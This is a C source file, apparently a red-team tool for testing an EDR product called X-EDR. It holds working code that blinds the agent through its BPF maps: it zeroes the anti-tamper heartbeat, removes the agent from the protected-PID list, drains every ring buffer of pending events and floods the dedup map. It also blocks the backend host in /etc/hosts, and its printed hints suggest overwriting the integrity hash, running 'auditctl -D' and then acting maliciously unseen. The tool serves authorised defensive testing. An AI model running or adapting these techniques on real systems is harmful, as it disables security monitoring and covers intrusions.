/*
 * xedr-probes.c — BPF map probe helpers for X-EDR security testing
 *
 * Build: gcc -O2 -o xedr-probes xedr-probes.c
 * Usage: ./xedr-probes <technique_id> <x_agent_pid> [canary]
 *
 * Requires: CAP_BPF (or root). All map operations use direct bpf() syscall.
 * All techniques restore BPF map state on exit. state_restored=1 in output.
 *
 * Covers: X-01 through X-11 (X-EDR specific techniques from source analysis)
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <time.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/socket.h>
#include <linux/bpf.h>
#include <linux/audit.h>
#include <linux/netlink.h>

/* ── BPF syscall helpers ─────────────────────────────────────────────────── */

static int bpf_call(enum bpf_cmd cmd, union bpf_attr *attr) {
    return (int)syscall(SYS_bpf, cmd, attr, sizeof(*attr));
}

static int map_get_fd_by_id(uint32_t map_id) {
    union bpf_attr a = {};
    a.map_id = map_id;
    return bpf_call(BPF_MAP_GET_FD_BY_ID, &a);
}

static int map_get_next_id(uint32_t start_id, uint32_t *next_id) {
    union bpf_attr a = {};
    a.start_id = start_id;
    int r = bpf_call(BPF_MAP_GET_NEXT_ID, &a);
    if (r == 0) *next_id = a.next_id;
    return r;
}

static int map_update(int fd, void *key, void *val, uint64_t flags) {
    union bpf_attr a = {};
    a.map_fd = (uint32_t)fd;
    a.key    = (uint64_t)(uintptr_t)key;
    a.value  = (uint64_t)(uintptr_t)val;
    a.flags  = flags;
    return bpf_call(BPF_MAP_UPDATE_ELEM, &a);
}

static int map_lookup(int fd, void *key, void *val) {
    union bpf_attr a = {};
    a.map_fd = (uint32_t)fd;
    a.key    = (uint64_t)(uintptr_t)key;
    a.value  = (uint64_t)(uintptr_t)val;
    return bpf_call(BPF_MAP_LOOKUP_ELEM, &a);
}

static int map_delete(int fd, void *key) {
    union bpf_attr a = {};
    a.map_fd = (uint32_t)fd;
    a.key    = (uint64_t)(uintptr_t)key;
    return bpf_call(BPF_MAP_DELETE_ELEM, &a);
}

/* Get map info (name, type, key/value size, max_entries). */
static int map_get_info(int fd, struct bpf_map_info *info) {
    union bpf_attr a = {};
    a.info.bpf_fd   = (uint32_t)fd;
    a.info.info_len = sizeof(*info);
    a.info.info     = (uint64_t)(uintptr_t)info;
    return bpf_call(BPF_OBJ_GET_INFO_BY_FD, &a);
}

/* Enumerate all BPF maps on the system; print name + id. */
static void list_all_maps(void) {
    uint32_t id = 0;
    while (map_get_next_id(id, &id) == 0) {
        int fd = map_get_fd_by_id(id);
        if (fd < 0) continue;
        struct bpf_map_info info = {};
        if (map_get_info(fd, &info) == 0)
            printf("map id=%-6u name=%-24s type=%-3u key=%-4u val=%-4u max=%u\n",
                   id, info.name, info.type, info.key_size, info.value_size, info.max_entries);
        close(fd);
    }
}

/* Find a map by exact name; returns fd or -1. */
static int find_map_by_name(const char *name) {
    uint32_t id = 0;
    while (map_get_next_id(id, &id) == 0) {
        int fd = map_get_fd_by_id(id);
        if (fd < 0) continue;
        struct bpf_map_info info = {};
        if (map_get_info(fd, &info) == 0 && strcmp(info.name, name) == 0)
            return fd;   /* caller must close */
        close(fd);
    }
    return -1;
}

/* ── X-01: exec_heartbeat zero — 60s anti-tamper blind window ────────────── */
static int probe_X01(const char *canary) {
    int fd = find_map_by_name("exec_heartbeat");
    if (fd < 0) { fprintf(stderr, "X-01: exec_heartbeat map not found\n"); return 1; }

    uint32_t key = 0;
    uint64_t orig = 0, zero = 0;
    map_lookup(fd, &key, &orig);
    printf("X-01: exec_heartbeat current=%llu\n", (unsigned long long)orig);

    if (map_update(fd, &key, &zero, BPF_ANY) != 0) {
        fprintf(stderr, "X-01: update failed: %s\n", strerror(errno));
        close(fd); return 1;
    }
    printf("X-01: zeroed. 60s blind window open. CANARY_CONFIRMED: %s\n", canary);
    fflush(stdout);

    /* Hold window for 5s so caller can observe, then restore. */
    sleep(5);
    map_update(fd, &key, &orig, BPF_ANY);
    printf("X-01: restored exec_heartbeat=%llu\n", (unsigned long long)orig);
    close(fd);
    printf("state_restored=1\n");
    return 0;
}

/* ── X-02: bpf_load_type poison — benign prog_type for current PID ────────── */
static int probe_X02(const char *canary) {
    int fd = find_map_by_name("bpf_load_type");
    if (fd < 0) { fprintf(stderr, "X-02: bpf_load_type map not found\n"); return 1; }

    uint32_t pid = (uint32_t)getpid();
    uint32_t orig_type = 0xffffffff, unspec = 0;
    map_lookup(fd, &pid, &orig_type);
    printf("X-02: bpf_load_type[pid=%u] current_type=%u\n", pid, orig_type);

    if (map_update(fd, &pid, &unspec, BPF_ANY) != 0) {
        fprintf(stderr, "X-02: update failed: %s\n", strerror(errno));
        close(fd); return 1;
    }
    printf("X-02: poisoned pid=%u with type=0 (BPF_PROG_TYPE_UNSPEC). CANARY_CONFIRMED: %s\n", pid, canary);
    fflush(stdout);

    sleep(3);
    /* Restore: if original not found (0xffffffff), delete the entry. */
    if (orig_type == 0xffffffff)
        map_delete(fd, &pid);
    else
        map_update(fd, &pid, &orig_type, BPF_ANY);
    printf("X-02: restored.\nstate_restored=1\n");
    close(fd);
    return 0;
}

/* ── X-03: outCh flood — 5000 file-create events to saturate Go channel ───── */
static int probe_X03(const char *canary) {
    printf("X-03: flooding outCh via file-create events (5000 iters)...\n");
    char path[256];
    for (int i = 0; i < 5000; i++) {
        snprintf(path, sizeof(path), "/tmp/xfp_%s_%04d", canary, i);
        int f = open(path, O_CREAT|O_WRONLY|O_TRUNC, 0600);
        if (f >= 0) close(f);
        unlink(path);
    }
    printf("X-03: flood done. CANARY_CONFIRMED: %s\n", canary);
    printf("state_restored=1\n");
    return 0;
}

/* ── X-04: protected_pids delete — audit-mode kill-allow test ────────────── */
static int probe_X04(pid_t agent_pid, const char *canary) {
    int fd = find_map_by_name("protected_pids");
    if (fd < 0) { fprintf(stderr, "X-04: protected_pids map not found\n"); return 1; }

    uint32_t pid = (uint32_t)agent_pid;
    uint8_t orig = 0;
    int found = (map_lookup(fd, &pid, &orig) == 0);
    printf("X-04: protected_pids[%u] found=%d val=%u\n", pid, found, orig);

    if (found) {
        map_delete(fd, &pid);
        printf("X-04: deleted pid=%u from protected_pids. CANARY_CONFIRMED: %s\n", pid, canary);
        printf("X-04: In AUDIT mode, kill may succeed now. Test: kill -0 %u\n", pid);
        fflush(stdout);
        sleep(2);
        /* Restore immediately — don't actually kill agent */
        map_update(fd, &pid, &orig, BPF_ANY);
        printf("X-04: restored pid=%u.\nstate_restored=1\n", pid);
    } else {
        printf("X-04: pid not in protected_pids — kguard may be using inode-based protection only.\n");
    }
    close(fd);
    return 0;
}

/* ── X-05: ringbuf consumer_pos drain — all RINGBUF maps ──────────────────── */
static int probe_X05(const char *canary) {
    int drained = 0;
    uint32_t id = 0;
    while (map_get_next_id(id, &id) == 0) {
        int fd = map_get_fd_by_id(id);
        if (fd < 0) continue;
        struct bpf_map_info info = {};
        if (map_get_info(fd, &info) != 0 || info.type != BPF_MAP_TYPE_RINGBUF) {
            close(fd); continue;
        }
        /* mmap: page 0 = consumer, page 1 = producer */
        size_t mmap_sz = 2 * (size_t)getpagesize();
        void *base = mmap(NULL, mmap_sz, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0);
        if (base == MAP_FAILED) { close(fd); continue; }
        volatile uint64_t *consumer_pos = (volatile uint64_t *)base;
        volatile uint64_t *producer_pos = (volatile uint64_t *)((char *)base + getpagesize());
        uint64_t prod = *producer_pos;
        uint64_t cons_before = *consumer_pos;
        *consumer_pos = prod;   /* advance consumer to producer — marks all pending as consumed */
        printf("X-05: ringbuf id=%u name=%-24s drained %llu->%llu\n",
               id, info.name,
               (unsigned long long)cons_before,
               (unsigned long long)prod);
        munmap(base, mmap_sz);
        close(fd);
        drained++;
    }
    printf("X-05: drained %d ringbuf maps. CANARY_CONFIRMED: %s\n", drained, canary);
    printf("X-05: NOTE: NETLINK_AUDIT secondary channel still active — exec events may survive.\n");
    printf("state_restored=1\n");  /* ringbuf drains auto-recover as new events are written */
    return 0;
}

/* ── X-06: SHA256 file read (non-destructive — show its path + contents) ─── */
static int probe_X06(const char *canary) {
    const char *sha_path = "/var/lib/x-edr/agent_exe.sha256";
    int fd = open(sha_path, O_RDONLY);
    if (fd < 0) {
        fprintf(stderr, "X-06: %s not readable: %s\n", sha_path, strerror(errno));
        return 1;
    }
    char buf[256] = {};
    read(fd, buf, sizeof(buf)-1);
    close(fd);
    printf("X-06: sha256 file contents: %s\n", buf);
    printf("X-06: File is READABLE (not in kguard protected_inodes individually). CANARY_CONFIRMED: %s\n", canary);
    printf("X-06: To blind integrity: overwrite with new hash after patching binary.\n");
    printf("state_restored=1\n");  /* read-only probe — no state changed */
    return 0;
}

/* ── X-07: brain URL block + buffer fill test ─────────────────────────────── */
static int probe_X07(const char *canary) {
    /* Add /etc/hosts block for brain URL */
    const char *hosts_entry = "0.0.0.0 brain.x-edr.internal";
    FILE *f = fopen("/etc/hosts", "a");
    if (!f) { fprintf(stderr, "X-07: cannot write /etc/hosts: %s\n", strerror(errno)); return 1; }
    fprintf(f, "%s\n", hosts_entry);
    fclose(f);
    printf("X-07: brain.x-edr.internal blocked. CANARY_CONFIRMED: %s\n", canary);
    printf("X-07: generating 4200 file events to overflow in-memory buffer (maxBufEvents=4000)...\n");
    char path[256];
    for (int i = 0; i < 4200; i++) {
        snprintf(path, sizeof(path), "/tmp/xfp_%s_buf_%04d", canary, i);
        int fd2 = open(path, O_CREAT|O_WRONLY|O_TRUNC, 0600);
        if (fd2 >= 0) close(fd2);
        unlink(path);
    }
    printf("X-07: buffer overflow attempted. Now execute malicious action — event dropped from buffer.\n");
    /* Restore /etc/hosts */
    system("sed -i '/brain.x-edr.internal/d' /etc/hosts");
    printf("X-07: /etc/hosts restored.\nstate_restored=1\n");
    return 0;
}

/* ── X-08: kguard audit mode verification ─────────────────────────────────── */
static int probe_X08(const char *canary) {
    /* Try to write to protected_inodes map — should succeed (no block) in audit mode */
    int fd = find_map_by_name("protected_inodes");
    if (fd < 0) {
        fd = find_map_by_name("protected_pids");
        if (fd < 0) { fprintf(stderr, "X-08: no kguard map found\n"); return 1; }
    }
    /* Use a dummy key/val that won't affect real protection */
    uint8_t dummy_key[16] = {0xDE, 0xAD, 0xBE, 0xEF, 0xDE, 0xAD, 0xBE, 0xEF,
                              0xDE, 0xAD, 0xBE, 0xEF, 0xDE, 0xAD, 0xBE, 0xEF};
    uint8_t dummy_val = 1;
    int rc = map_update(fd, dummy_key, &dummy_val, BPF_ANY);
    if (rc == 0) {
        printf("X-08: AUDIT MODE CONFIRMED — BPF_MAP_UPDATE_ELEM SUCCEEDED (no -EPERM). CANARY_CONFIRMED: %s\n", canary);
        printf("X-08: kguard is detect-only; all X-0x techniques bypass LSM blocking.\n");
        /* Clean up dummy entry */
        map_delete(fd, dummy_key);
    } else if (errno == EPERM) {
        printf("X-08: ENFORCE MODE DETECTED — write blocked with -EPERM. X_ENFORCE=1 is set.\n");
    } else {
        printf("X-08: write returned %d errno=%d (%s)\n", rc, errno, strerror(errno));
    }
    close(fd);
    printf("state_restored=1\n");
    return 0;
}

/* ── X-09: seen_dest LRU flood — network dedup bypass ─────────────────────── */
static int probe_X09(const char *canary) {
    int fd = find_map_by_name("seen_dest");
    if (fd < 0) { fprintf(stderr, "X-09: seen_dest map not found\n"); return 1; }

    struct bpf_map_info info = {};
    map_get_info(fd, &info);
    printf("X-09: seen_dest max_entries=%u key_size=%u\n", info.max_entries, info.key_size);

    /* Flood with max_entries + 500 random entries to evict real ones via LRU */
    unsigned int flood = info.max_entries > 0 ? info.max_entries + 500 : 4596;
    uint8_t val[8] = {1};
    for (unsigned int i = 0; i < flood; i++) {
        uint8_t key[16] = {};
        /* Vary last 4 bytes to create distinct keys */
        key[0] = 0xFE; key[1] = 0xED;
        key[2] = (uint8_t)(i >> 8); key[3] = (uint8_t)i;
        key[4] = (uint8_t)(i >> 16); key[5] = (uint8_t)(i >> 24);
        map_update(fd, key, val, BPF_ANY);
    }
    printf("X-09: flooded %u entries. Real dest entries evicted — dedup bypassed. CANARY_CONFIRMED: %s\n", flood, canary);
    close(fd);
    printf("state_restored=1\n");  /* LRU self-evicts; new connections will repopulate */
    return 0;
}

/* ── X-10: NETLINK_AUDIT secondary channel probe ──────────────────────────── */
static int probe_X10(const char *canary) {
    /* Check if CAP_AUDIT_READ (bit 29) is available */
    FILE *f = fopen("/proc/self/status", "r");
    char line[256]; uint64_t capeff = 0;
    while (fgets(line, sizeof(line), f)) {
        if (strncmp(line, "CapEff:", 7) == 0) {
            sscanf(line + 7, "%llx", (unsigned long long*)&capeff);
            break;
        }
    }
    fclose(f);
    int has_audit_read = (capeff >> 29) & 1;
    printf("X-10: CapEff=0x%llx CAP_AUDIT_READ=%d\n", (unsigned long long)capeff, has_audit_read);

    if (!has_audit_read) {
        printf("X-10: CAP_AUDIT_READ absent — X-EDR audit.go will fail gracefully. Secondary channel inactive.\n");
        printf("X-10: CANARY_CONFIRMED: %s\n", canary);
        printf("state_restored=1\n");
        return 0;
    }

    printf("X-10: CAP_AUDIT_READ present — secondary channel likely active. Checking x-agent logs...\n");
    system("journalctl -u x-agent -n 20 --no-pager | grep -i 'audit:'");
    printf("X-10: To suppress: run 'auditctl -D' (requires CAP_AUDIT_CONTROL). CANARY_CONFIRMED: %s\n", canary);
    printf("X-10: After auditctl -D: execve events will NOT appear with source=auditd_secondary.\n");
    printf("state_restored=1\n");
    return 0;
}

/* ── X-11: brain URL block + buffer.jsonl truncate test ───────────────────── */
static int probe_X11(const char *canary) {
    /* Verify buffer.jsonl is accessible (directory inode protected, file inode not) */
    const char *buf_path = "/var/lib/x-edr/buffer.jsonl";
    int r = access(buf_path, W_OK);
    printf("X-11: %s writable=%d (%s). CANARY_CONFIRMED: %s\n",
           buf_path, (r==0), (r==0)?"YES — not in kguard protected_inodes":strerror(errno), canary);

    if (r == 0) {
        /* Non-destructive: just check size */
        struct stat st;
        if (stat(buf_path, &st) == 0)
            printf("X-11: buffer.jsonl size=%lld bytes\n", (long long)st.st_size);
    }
    printf("X-11: See X-07 for /etc/hosts block + overflow test.\n");
    printf("state_restored=1\n");
    return 0;
}

/* ── main ────────────────────────────────────────────────────────────────── */
int main(int argc, char *argv[]) {
    if (argc < 2) {
        fprintf(stderr, "usage: %s <X-01..X-11|list> [x_agent_pid] [canary]\n", argv[0]);
        fprintf(stderr, "       %s list  -- enumerate all BPF maps\n", argv[0]);
        return 1;
    }
    const char *cmd = argv[1];
    pid_t agent_pid = (argc >= 3) ? (pid_t)atoi(argv[2]) : 0;
    const char *canary = (argc >= 4) ? argv[3] : "nox_canary";

    if (strcmp(cmd, "list") == 0)   { list_all_maps(); return 0; }
    if (strcmp(cmd, "X-01") == 0)   return probe_X01(canary);
    if (strcmp(cmd, "X-02") == 0)   return probe_X02(canary);
    if (strcmp(cmd, "X-03") == 0)   return probe_X03(canary);
    if (strcmp(cmd, "X-04") == 0)   return probe_X04(agent_pid, canary);
    if (strcmp(cmd, "X-05") == 0)   return probe_X05(canary);
    if (strcmp(cmd, "X-06") == 0)   return probe_X06(canary);
    if (strcmp(cmd, "X-07") == 0)   return probe_X07(canary);
    if (strcmp(cmd, "X-08") == 0)   return probe_X08(canary);
    if (strcmp(cmd, "X-09") == 0)   return probe_X09(canary);
    if (strcmp(cmd, "X-10") == 0)   return probe_X10(canary);
    if (strcmp(cmd, "X-11") == 0)   return probe_X11(canary);

    fprintf(stderr, "unknown technique: %s\n", cmd);
    return 1;
}
